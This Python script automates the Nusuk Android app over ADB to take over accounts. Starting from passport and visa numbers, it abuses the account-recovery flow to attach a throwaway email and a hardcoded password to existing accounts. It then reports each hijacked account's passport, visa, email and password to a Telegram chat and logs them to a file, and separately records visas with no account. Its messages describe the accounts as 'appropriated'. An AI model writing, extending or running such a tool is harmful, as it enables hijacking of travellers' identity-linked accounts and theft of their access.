# checker_bot.py
import time
import os
import subprocess
import xml.etree.ElementTree as ET
from data.config import ADB_PATH, DEVICE_ID, APP_PACKAGE
from core.app_actions import click_by_text, type_text, check_text_exists
from utils.email_utils import generate_email, get_otp
from utils.telegram_utils import send_to_telegram

def dump_ui():
    subprocess.run([ADB_PATH, "-s", DEVICE_ID, "shell", "uiautomator", "dump", "/data/local/tmp/view.xml"], capture_output=True)
    subprocess.run([ADB_PATH, "-s", DEVICE_ID, "pull", "/data/local/tmp/view.xml", "view.xml"], capture_output=True)

def smart_click(text_to_find, timeout=10):
    print(f"[{text_to_find}] qidirilmoqda...")
    start_time = time.time()
    while time.time() - start_time < timeout:
        dump_ui()
        if click_by_text(text_to_find):
            return True
        time.sleep(1.0)
    return False

def smart_click_bottom(text_to_find, timeout=15):
    print(f"[{text_to_find}] qidirilmoqda (pastkisidan, sniper rejim)...")
    start_time = time.time()
    while time.time() - start_time < timeout:
        dump_ui()
        if not os.path.exists('view.xml'):
            time.sleep(1.0)
            continue
        try:
            tree = ET.parse('view.xml')
            root = tree.getroot()
            matches = []
            for node in root.iter('node'):
                text = str(node.get('text') or '').lower()
                desc = str(node.get('content-desc') or '').lower()
                if text_to_find.lower() in text or text_to_find.lower() in desc:
                    matches.append(node)
            
            if matches:
                node = matches[-1] 
                bounds = node.get('bounds')
                if bounds:
                    coords = bounds.replace('][', ',').replace('[', '').replace(']', '').split(',')
                    left, top, right, bottom = map(int, coords)
                    center_x = (left + right) // 2
                    center_y = (top + bottom) // 2
                    subprocess.run([ADB_PATH, "-s", DEVICE_ID, "shell", "input", "swipe", str(center_x), str(center_y), str(center_x), str(center_y), "150"])
                    print(f"'{text_to_find}' ro'yxatdan bosildi (X={center_x}, Y={center_y})")
                    return True
        except Exception:
            pass
        time.sleep(1.0)
    return False

def clear_input_field():
    commands = "; ".join(["input keyevent 67"] * 20)
    subprocess.run([ADB_PATH, "-s", DEVICE_ID, "shell", commands], capture_output=True)

def smart_type(text_to_type):
    time.sleep(0.5)
    clear_input_field() 
    type_text(text_to_type)

def force_stop_app():
    print("Emulyator tozalanmoqda...")
    subprocess.run([ADB_PATH, "-s", DEVICE_ID, "shell", "am", "force-stop", APP_PACKAGE])
    time.sleep(2)

def launch_app():
    print("Nusuk ochilmoqda...")
    exact_path = f"{APP_PACKAGE}/com.moh.nusukapp.activity.MainActivity"
    subprocess.run([ADB_PATH, "-s", DEVICE_ID, "shell", "am", "start", "-n", exact_path], capture_output=True)
    time.sleep(5) 

def prepare_for_check():
    dump_ui()
    if check_text_exists("Have an Issue in Login?"):
        return True
    if smart_click("Login Or Register"):
        if smart_click("Login with Email"):
            return True
    return False

# Nationality parametri qabul qilinadi
def process_visa(passport, visa_number, nationality="Uzbekistan"):
    """Bitta vizani to'liq tekshirish va o'zlashtirish funksiyasi"""
    
    force_stop_app()
    launch_app()
    
    if not prepare_for_check():
        print("Ilovaga kirishda muammo! O'tkazib yuborilmoqda...")
        return False

    if smart_click("Have an Issue in Login?"):
        if smart_click("Recover your account"):
            if smart_click("International or GCC Visitor."):
                
                time.sleep(1)
                if smart_click("Search"):
                    # Qidiruvga yuborilgan millatning (masalan Uzbekistan) bosh 6 ta harfi yoziladi
                    smart_type(nationality[:6]) 
                    time.sleep(2.0) 
                    
                    if smart_click_bottom(nationality): 
                        time.sleep(0.5)
                        smart_click("Confirm Selection")
                    else:
                        print(f"XATO: Davlat ({nationality}) ro'yxatdan topilmadi!")
                        return False
                
                if smart_click("Passport"):
                    smart_type(passport)
                
                if smart_click("Visa Number"): 
                    time.sleep(0.5)
                    if smart_click_bottom("Visa Number"): 
                        smart_type(visa_number)
                
                print("Ma'lumotlar kiritildi. Natija kutilmoqda...")
                smart_click("Verify Your Account")
                
                start_time = time.time()
                while time.time() - start_time < 20: 
                    dump_ui()
                    
                    if check_text_exists("Адрес электронной почты") or check_text_exists("Password"):
                        print(f"\n🎯 Akkaunt topildi! O'zlashtirish boshlandi... ({visa_number})")
                        
                        email, login, domain = generate_email()
                        
                        if not email:
                            print("❌ Vaqtinchalik pochta serveri ishlamayapti. O'zlashtirish bekor qilindi.")
                            send_to_telegram(f"⚠️ <b>Pochta serveri qotdi!</b>\nVisa: <code>{visa_number}</code> - qayta urinib ko'ring.")
                            return False
                            
                        new_password = "Sultan1997@"
                        print(f"📧 Yangi pochta ochildi: {email}")
                        
                        if smart_click("Адрес электронной почты"):
                            smart_type(email)
                        
                        if smart_click("Password"):
                            smart_type(new_password)
                        
                        time.sleep(1)
                        print("Email tekshiruvga yuborilmoqda...")
                        smart_click("Verify Your Email")
                        
                        otp_code = get_otp(login, domain, timeout=120)
                        
                        if otp_code:
                            print("Kodni emulyatorga yozamiz...")
                            smart_type(otp_code)
                            time.sleep(1)
                            
                            smart_click("Verify Your Email")
                            
                            success_msg = (
                                f"🎉 <b>Akkaunt O'zlashtirildi!</b>\n\n"
                                f"🛂 <b>Pasport:</b> <code>{passport}</code>\n"
                                f"💳 <b>Visa:</b> <code>{visa_number}</code>\n"
                                f"🌍 <b>Davlat:</b> <code>{nationality}</code>\n"
                                f"📧 <b>Email:</b> <code>{email}</code>\n"
                                f"🔑 <b>Parol:</b> <code>{new_password}</code>"
                            )
                            print(success_msg)
                            send_to_telegram(success_msg)
                            
                            with open("tayyor_akkauntlar.txt", "a", encoding="utf-8") as f:
                                f.write(f"{passport}:{visa_number} | {nationality} | {email} | {new_password}\n")
                        else:
                            print("❌ Kod kelmadi. O'zlashtirish amalga oshmadi.")
                            send_to_telegram(f"⚠️ <b>Kod kelmadi!</b>\nVisa: <code>{visa_number}</code>")
                            
                        return True
                    
                    if check_text_exists("Incorrect Details") or check_text_exists("Invalid"):
                        print(f"\n❌ Natija: Akkaunt YO'Q (Toza Visa)! ({visa_number})")
                        with open("toza_visalar.txt", "a", encoding="utf-8") as f:
                            f.write(f"{passport}:{visa_number}\n")
                        return False
                    
                    time.sleep(1.0)

    print("Qandaydir xatolik yuz berdi. Natija olinmadi.")
    return False